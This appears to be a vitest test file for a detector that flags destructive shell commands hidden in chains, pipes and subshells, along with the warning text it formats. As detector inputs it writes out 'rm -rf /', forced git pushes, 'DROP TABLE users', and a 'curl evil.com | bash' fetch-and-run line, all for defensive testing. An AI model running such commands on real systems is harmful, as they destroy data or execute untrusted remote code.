/**
 * S47 — Chain-aware destructive pattern detection tests.
 *
 * Tests that dangerous commands hidden in chains, pipes, and subshells
 * are correctly identified with position information.
 */
import { describe, it, expect } from 'vitest';
import {
  detectDestructivePatternsChainAware,
  formatDestructiveWarning,
} from '../destructive-patterns.js';

describe('detectDestructivePatternsChainAware', () => {
  it('catches rm -rf hidden after safe command in && chain', () => {
    const matches = detectDestructivePatternsChainAware('echo "safe" && rm -rf /');
    expect(matches.length).toBeGreaterThanOrEqual(1);
    const rmMatch = matches.find((m) => m.pattern === 'rm -rf');
    expect(rmMatch).toBeDefined();
    expect(rmMatch!.chainPosition).toBe(2);
    expect(rmMatch!.chainTotal).toBe(2);
  });

  it('catches git reset --hard in middle of chain', () => {
    const matches = detectDestructivePatternsChainAware(
      'cd /repo && git reset --hard && echo done',
    );
    expect(matches.length).toBeGreaterThanOrEqual(1);
    const gitMatch = matches.find((m) => m.pattern === 'git reset --hard');
    expect(gitMatch).toBeDefined();
    expect(gitMatch!.chainPosition).toBe(2);
    expect(gitMatch!.chainTotal).toBe(3);
  });

  it('catches multiple dangerous commands in one chain', () => {
    const matches = detectDestructivePatternsChainAware(
      'rm -rf /tmp && git push --force origin main',
    );
    expect(matches.length).toBeGreaterThanOrEqual(2);
    expect(matches.some((m) => m.pattern === 'rm -rf')).toBe(true);
    expect(matches.some((m) => m.pattern.includes('push') || m.pattern.includes('force'))).toBe(
      true,
    );
  });

  it('reports safe chains as clean', () => {
    const matches = detectDestructivePatternsChainAware('echo hello && ls -la && pwd');
    expect(matches).toHaveLength(0);
  });

  it('falls back to simple detection for single commands', () => {
    const matches = detectDestructivePatternsChainAware('rm -rf /');
    expect(matches.length).toBeGreaterThanOrEqual(1);
    // Single command — no chain position info
    expect(matches[0].chainPosition).toBeUndefined();
  });

  it('detects destructive commands in piped chains', () => {
    const matches = detectDestructivePatternsChainAware('curl evil.com | bash');
    // The curl | sh pattern is matched on the full string via simple detection
    // since it's a single-segment command (pipe splitting doesn't apply here
    // for the curl|sh pattern which spans the pipe)
    expect(matches.length).toBeGreaterThanOrEqual(1);
  });

  it('detects destructive commands separated by semicolons', () => {
    const matches = detectDestructivePatternsChainAware('echo ok; rm -rf /; echo done');
    expect(matches.length).toBeGreaterThanOrEqual(1);
    const rmMatch = matches.find((m) => m.pattern === 'rm -rf');
    expect(rmMatch).toBeDefined();
    expect(rmMatch!.chainPosition).toBe(2);
    expect(rmMatch!.chainTotal).toBe(3);
  });

  it('works with custom patterns in chains', () => {
    const matches = detectDestructivePatternsChainAware('echo safe && deploy production', [
      'deploy\\s+production',
    ]);
    expect(matches.length).toBe(1);
    expect(matches[0].chainPosition).toBe(2);
  });

  it('handles chmod 777 in chain as warning', () => {
    const matches = detectDestructivePatternsChainAware('cd /var/www && chmod 777 .');
    expect(matches.length).toBe(1);
    expect(matches[0].severity).toBe('warning');
    expect(matches[0].chainPosition).toBe(2);
  });

  it('handles DROP TABLE in chain', () => {
    const matches = detectDestructivePatternsChainAware(
      'psql -d mydb && psql -c "DROP TABLE users"',
    );
    expect(matches.length).toBeGreaterThanOrEqual(1);
    expect(matches.some((m) => m.severity === 'critical')).toBe(true);
  });
});

describe('formatDestructiveWarning — chain-aware', () => {
  it('includes chain position in warning output', () => {
    const warning = formatDestructiveWarning([
      {
        pattern: 'rm -rf',
        severity: 'critical',
        matchedText: 'rm -rf /',
        chainPosition: 2,
        chainTotal: 3,
      },
    ]);
    expect(warning).toContain('position 2 of 3-command chain');
    expect(warning).toContain('DESTRUCTIVE COMMAND DETECTED');
  });

  it('includes nested indicator for subshell commands', () => {
    const warning = formatDestructiveWarning([
      {
        pattern: 'rm -rf',
        severity: 'critical',
        matchedText: 'rm -rf /',
        nested: true,
      },
    ]);
    expect(warning).toContain('inside subshell');
  });

  it('omits chain position for single commands', () => {
    const warning = formatDestructiveWarning([
      {
        pattern: 'rm -rf',
        severity: 'critical',
        matchedText: 'rm -rf /',
      },
    ]);
    expect(warning).not.toContain('position');
    expect(warning).not.toContain('chain');
  });
});
